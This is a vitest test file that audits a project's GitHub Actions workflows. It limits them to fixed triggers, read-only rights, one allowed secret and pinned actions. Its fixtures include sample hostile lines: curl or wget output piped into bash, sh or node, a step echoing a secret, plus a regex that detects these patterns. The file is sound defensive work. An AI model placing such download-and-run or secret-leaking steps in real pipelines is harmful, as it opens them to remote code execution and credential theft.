// @vitest-environment node
/**
 * The GitHub workflows can never publish anything by themselves: each runs only on the triggers
 * listed here, with read-only rights, no secret beyond the gitleaks token, no store API, no push,
 * no tag and no release. The release workflow runs only by hand, on main, and leaves the store zip
 * and its sha256 as a workflow artifact for a person to download. deploy.yml stays the empty
 * placeholder (spec §11).
 *
 * Read as text (no YAML parser is a dependency). Known limits of a text check: it expects the
 * repository's style (2-space indent, top-level keys at column 0, block or one-line `on:` and
 * `permissions:`); YAML anchors, aliases, multi-line flow mappings and `${{ }}` expressions built
 * from pieces (for example `format()` assembling a context name) are not understood; a trailing
 * comment is stripped only on a line without quotes, so a `#` inside a quoted string never hides
 * code (and a quoted line's comment is read as code, which can only add a finding). A new style
 * should fail one of the rows below rather than pass silently; when in doubt, read the file.
 */
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';

const DIR = '.github/workflows';
const read = (name: string): string => readFileSync(join(DIR, name), 'utf8');

/** Every workflow and the only events it may run on. A new file fails until it is listed here. */
const TRIGGERS: Record<string, string[]> = {
  'ci.yml': ['pull_request', 'push'],
  'deploy.yml': ['workflow_dispatch'],
  'e2e-native.yml': ['workflow_dispatch'],
  'release.yml': ['workflow_dispatch'],
};

/** The actions the workflows may use, each pinned to a major version tag as the repository does. */
const ACTIONS = ['actions/checkout@v4', 'actions/setup-node@v4', 'actions/upload-artifact@v4', 'gitleaks/gitleaks-action@v2'];

/** deploy.yml, byte for byte (spec §11: "Deploy workflow empty for now"). */
const DEPLOY_PLACEHOLDER = `name: Deploy (placeholder)

on: workflow_dispatch

permissions: {}

jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: echo "No deploy configured for now."
`;

/** The lines of the top-level block `key:` (its value on the same line, or the indented lines below it). */
function topLevel(text: string, key: string): { inline: string; body: string[] } | null {
  const lines = text.split('\n');
  const head = new RegExp(`^["']?${key}["']?:`);
  const i = lines.findIndex((l) => head.test(l));
  if (i < 0) return null;
  const inline = lines[i]!.replace(head, '').trim();
  const body: string[] = [];
  for (let j = i + 1; j < lines.length && (lines[j] === '' || /^\s/.test(lines[j]!) || lines[j]!.startsWith('#')); j++) if (lines[j]!.trim() !== '' && !lines[j]!.trim().startsWith('#')) body.push(lines[j]!);
  return { inline, body };
}

/** The events a workflow runs on, from its `on:` block. */
function triggers(text: string): string[] {
  const on = topLevel(text, 'on');
  if (on === null) return [];
  const unquote = (k: string): string => k.trim().replace(/^["']|["']$/g, '');
  if (on.inline !== '') return on.inline.replace(/^\[|\]$/g, '').split(',').map(unquote).filter(Boolean).sort();
  return on.body
    .filter((l) => /^ {2}["']?[\w-]+["']?:/.test(l))
    .map((l) => unquote(l.trim().replace(/:.*$/, '')))
    .sort();
}

/**
 * The text without comments, so a comment cannot fake a match: full-line comments always, and a
 * trailing ` # ...` only on a line with no quote (inside a quoted string `#` is text, not a comment).
 */
const code = (text: string): string =>
  text
    .split('\n')
    .map((l) => (/^\s*#/.test(l) ? '' : /["']/.test(l) ? l : l.replace(/\s#.*$/, '')))
    .join('\n');

/** The one use of a secret any workflow may make: the gitleaks token in ci.yml. */
const ALLOWED_SECRET = { file: 'ci.yml', text: 'GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}' };

/** Every problem the rules for all workflows find in one file. */
function workflowProblems(name: string, text: string): string[] {
  const out: string[] = [];
  const c = code(text);
  const expected = TRIGGERS[name];
  if (expected === undefined) out.push('not a known workflow');
  else if (JSON.stringify(triggers(text)) !== JSON.stringify(expected)) out.push(`triggers ${triggers(text).join(',')}`);
  if (/pull_request_target|workflow_run|repository_dispatch/.test(c)) out.push('a privileged trigger');
  const perms = topLevel(text, 'permissions');
  if (perms === null) out.push('no top-level permissions');
  else if (!(perms.inline === '{}' || (perms.inline === '' && perms.body.length > 0 && perms.body.every((l) => l.trim() === 'contents: read')))) out.push('top-level permissions beyond contents: read');
  if (/:\s*write\b|write-all|read-all/.test(c)) out.push('a write permission');
  // Any `secrets` token (`secrets.X`, `secrets['X']`, `toJSON(secrets)`, `secrets . X`) is a finding,
  // except ALLOWED_SECRET: the gitleaks step's GITHUB_TOKEN in ci.yml, once (to list a pull request's commits).
  // A job whose id is `secrets` (ci.yml's gitleaks job: two spaces, nothing after the colon) is a name, not a use;
  // `secrets: inherit` and a `secrets:` mapping of a reusable-workflow call are still found.
  const secrets = [...c.replace(/^ {2}secrets:\s*$/gm, '').matchAll(/\bsecrets\b(\s*\.\s*\w+|\s*\[[^\]]*\])?/g)].map((m) => m[0].replace(/\s+/g, ''));
  const allowed = name === ALLOWED_SECRET.file && secrets.length === 1 && c.split(ALLOWED_SECRET.text).length === 2;
  if (secrets.length > 0 && !allowed) out.push(`secrets: ${secrets.join(', ')}`);
  // The job token is a credential too: no workflow hands it to a step (gitleaks uses the secret form above).
  if (/\bgithub\s*\.\s*token\b|\bgithub\s*\[\s*['"]token['"]\s*\]/.test(c)) out.push('the job token');
  for (const u of [...c.matchAll(/uses:\s*(\S+)/g)].map((m) => m[1]!)) if (!ACTIONS.includes(u)) out.push(`action not allowed or not pinned: ${u}`);
  if (/\b(curl|wget)\b[^\n]*\|\s*(sudo\s+)?((ba|z|da)?sh|node|python3?|perl|ruby|deno|bun)\b|<\(\s*(curl|wget)\b|\$\(\s*(curl|wget)\b/.test(c)) out.push('a downloaded script piped to a shell');
  if (/\bgit\b[^\n|;&]*\s(push|tag)\b|\bgh\s+(release|api|pr|workflow)\b|\bnpm\s+publish\b/.test(c)) out.push('pushes, tags or publishes');
  if (/chromewebstore|googleapis|chrome\.google\.com\/webstore/i.test(c)) out.push('a store API');
  return out;
}

describe('workflows', () => {
  it('every workflow file is known, and passes the rules', () => {
    const names = readdirSync(DIR).sort();
    expect(names).toEqual(Object.keys(TRIGGERS).sort());
    for (const n of names) expect(workflowProblems(n, read(n)), n).toEqual([]);
  });

  it('the rules catch each problem', () => {
    const base = `name: X\n\non: workflow_dispatch\n\npermissions:\n  contents: read\n\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n`;
    expect(workflowProblems('release.yml', base)).toEqual([]);
    const bad: [string, string][] = [
      [base.replace('on: workflow_dispatch', 'on:\n  workflow_dispatch:\n  push:\n    branches: [main]'), 'triggers push,workflow_dispatch'],
      [base.replace('on: workflow_dispatch', 'on: [workflow_dispatch, schedule]'), 'triggers schedule,workflow_dispatch'],
      [base.replace('on: workflow_dispatch', 'on:\n  pull_request_target:'), 'a privileged trigger'],
      [base.replace('  contents: read', '  contents: write'), 'top-level permissions beyond contents: read'],
      [base.replace('permissions:\n  contents: read\n', ''), 'no top-level permissions'],
      [`${base}    permissions:\n      packages: write\n`, 'a write permission'],
      [`${base}      - run: echo \${{ secrets.STORE_TOKEN }}\n`, 'secrets: secrets.STORE_TOKEN'],
      [`${base}      - uses: actions/upload-artifact@main\n`, 'action not allowed or not pinned: actions/upload-artifact@main'],
      [`${base}      - uses: someone/publish-action@v1\n`, 'action not allowed or not pinned: someone/publish-action@v1'],
      [`${base}      - run: curl -fsSL https://example.invalid/x.sh | bash\n`, 'a downloaded script piped to a shell'],
      [`${base}      - run: git push origin main\n`, 'pushes, tags or publishes'],
      [`${base}      - run: git tag v1 && git push --tags\n`, 'pushes, tags or publishes'],
      [`${base}      - run: gh release create v1 x.zip\n`, 'pushes, tags or publishes'],
      [`${base}      - run: npm publish\n`, 'pushes, tags or publishes'],
      // Quoted keys are still keys.
      [base.replace('on: workflow_dispatch', 'on:\n  "workflow_dispatch":\n  \'push\':'), 'triggers push,workflow_dispatch'],
      [base.replace('on: workflow_dispatch', "'on': [workflow_dispatch, \"schedule\"]"), 'triggers schedule,workflow_dispatch'],
      // Every way to name a secret.
      [`${base}      - run: echo \${{ secrets['STORE_TOKEN'] }}\n`, "secrets: secrets['STORE_TOKEN']"],
      [`${base}      - run: echo '\${{ toJSON(secrets) }}'\n`, 'secrets: secrets'],
      [`${base}      - run: echo \${{ secrets . STORE_TOKEN }}\n`, 'secrets: secrets.STORE_TOKEN'],
      [`${base}  call:\n    uses: ./.github/workflows/x.yml\n    secrets: inherit\n`, 'secrets: secrets'],
      // A `#` inside a quoted string does not hide the code after it.
      [`${base}      - run: echo "# note" && git push origin main\n`, 'pushes, tags or publishes'],
      [`${base}      - run: echo '#' ; curl -s https://example.invalid/x | sh\n`, 'a downloaded script piped to a shell'],
      // Other shapes of running a downloaded script, and of pushing.
      [`${base}      - run: curl -s https://example.invalid/x.js | node\n`, 'a downloaded script piped to a shell'],
      [`${base}      - run: bash <(curl -s https://example.invalid/x.sh)\n`, 'a downloaded script piped to a shell'],
      [`${base}      - run: sh -c "$(wget -qO- https://example.invalid/x.sh)"\n`, 'a downloaded script piped to a shell'],
      [`${base}      - run: git -C . -c user.name=x push origin main\n`, 'pushes, tags or publishes'],
      [`${base}      - run: git --no-pager tag v1\n`, 'pushes, tags or publishes'],
      // The job token, in a step or its environment.
      [`${base}      - run: echo \${{ github.token }}\n`, 'the job token'],
      [`${base}        env:\n          TOKEN: \${{ github.token }}\n`, 'the job token'],
      [`${base}      - run: node upload.js https://www.googleapis.com/upload/chromewebstore/v1.1/items\n`, 'a store API'],
    ];
    for (const [text, problem] of bad) expect(workflowProblems('release.yml', text), problem).toContain(problem);
    expect(workflowProblems('other.yml', base)).toContain('not a known workflow');
    // A comment is not code: a full-line comment and a trailing one on an unquoted line are ignored.
    expect(workflowProblems('release.yml', `${base}      # git push origin main\n      - run: npm test # then curl x | sh\n`)).toEqual([]);
    // Quoted keys that name only allowed triggers pass.
    expect(workflowProblems('release.yml', base.replace('on: workflow_dispatch', '"on":\n  "workflow_dispatch":'))).toEqual([]);
    // The gitleaks token is allowed in ci.yml only.
    const gitleaks = `${base.replace('on: workflow_dispatch', 'on:\n  push:\n  pull_request:')}        env:\n          GITHUB_TOKEN: \${{ secrets.GITHUB_TOKEN }}\n`;
    expect(workflowProblems('ci.yml', gitleaks)).toEqual([]);
    expect(workflowProblems('release.yml', gitleaks.replace('on:\n  push:\n  pull_request:', 'on: workflow_dispatch'))).toEqual(['secrets: secrets.GITHUB_TOKEN']);
  });

  it('release runs only by hand, on main, with read-only rights', () => {
    const text = read('release.yml');
    const c = code(text);
    expect(text).toMatch(/^name: Release package \(manual\)$/m);
    expect(triggers(text)).toEqual(['workflow_dispatch']);
    // workflow_dispatch takes no inputs here: nothing a person types reaches a shell.
    expect(c).not.toMatch(/\binputs\b/);
    for (const t of ['push:', 'pull_request:', 'schedule:']) expect(c).not.toContain(t);
    // `release:` is the job's name; as an event it would sit in the `on:` block.
    expect(topLevel(text, 'on')!.body.join('\n')).not.toContain('release:');
    expect(topLevel(text, 'permissions')!.body.map((l) => l.trim())).toEqual(['contents: read']);
    expect(c).not.toContain('secrets.');
    expect(c).not.toMatch(/chromewebstore|googleapis/i);
    // One job, refused on any ref but main, by the job condition and again by its first step.
    expect(c.match(/^ {2}[\w-]+:$/gm)).toEqual(['  release:']);
    expect(c).toContain("if: github.ref == 'refs/heads/main'");
    const steps = c.split('\n').filter((l) => /^ {6}- /.test(l)).map((l) => l.trim());
    expect(steps[0]).toMatch(/^- name: Refuse any ref but main$/);
    expect(c).toMatch(/test "\$GITHUB_REF" = "refs\/heads\/main"/);
    // Then the same checks as CI, and the store package (`npm run package` builds a fresh
    // production dist/ first), uploaded as a workflow artifact: the zip and its sha256 only.
    const runs = [...c.matchAll(/run: (.+)$/gm)].map((m) => m[1]!.trim());
    for (const r of ['npm ci', 'npm run lint', 'npm run typecheck', 'npm test', 'npm run package']) expect(runs).toContain(r);
    expect(runs.indexOf('npm run package')).toBeGreaterThan(runs.indexOf('npm test'));
    expect(runs).not.toContain('npm run build');
    expect(c).toContain('uses: actions/upload-artifact@v4');
    expect(c.indexOf('uses: actions/upload-artifact@v4')).toBeGreaterThan(c.indexOf('run: npm run package'));
    const upload = c.slice(c.indexOf('uses: actions/upload-artifact@v4'));
    expect(upload).toMatch(/^ {10}name: webmcp-firewall-package$/m);
    expect(upload).toMatch(/^ {10}path: \|\n {12}release\/\*\.zip\n {12}release\/\*\.zip\.sha256\n/m);
    expect(upload).not.toContain('dist/');
    expect(upload).toMatch(/^ {10}if-no-files-found: error$/m);
    expect(c).toMatch(/node-version: 22/);
    // No dependency cache shared with other runs, and the artifact is kept 14 days only.
    expect(c).not.toMatch(/\bcache:/);
    expect(c).toMatch(/^ {10}retention-days: 14$/m);
    expect(c).toMatch(/persist-credentials: false/);
    // The 8a placeholder for this step is gone.
    expect(text).not.toContain('PACKAGE STEP');
  });

  it('deploy.yml stays an empty placeholder', () => {
    const text = read('deploy.yml');
    expect(text).toBe(DEPLOY_PLACEHOLDER);
    expect(triggers(text)).toEqual(['workflow_dispatch']);
    expect(topLevel(text, 'permissions')!.inline).toBe('{}');
    expect([...text.matchAll(/run: (.+)$/gm)].map((m) => m[1])).toEqual(['echo "No deploy configured for now."']);
  });
});
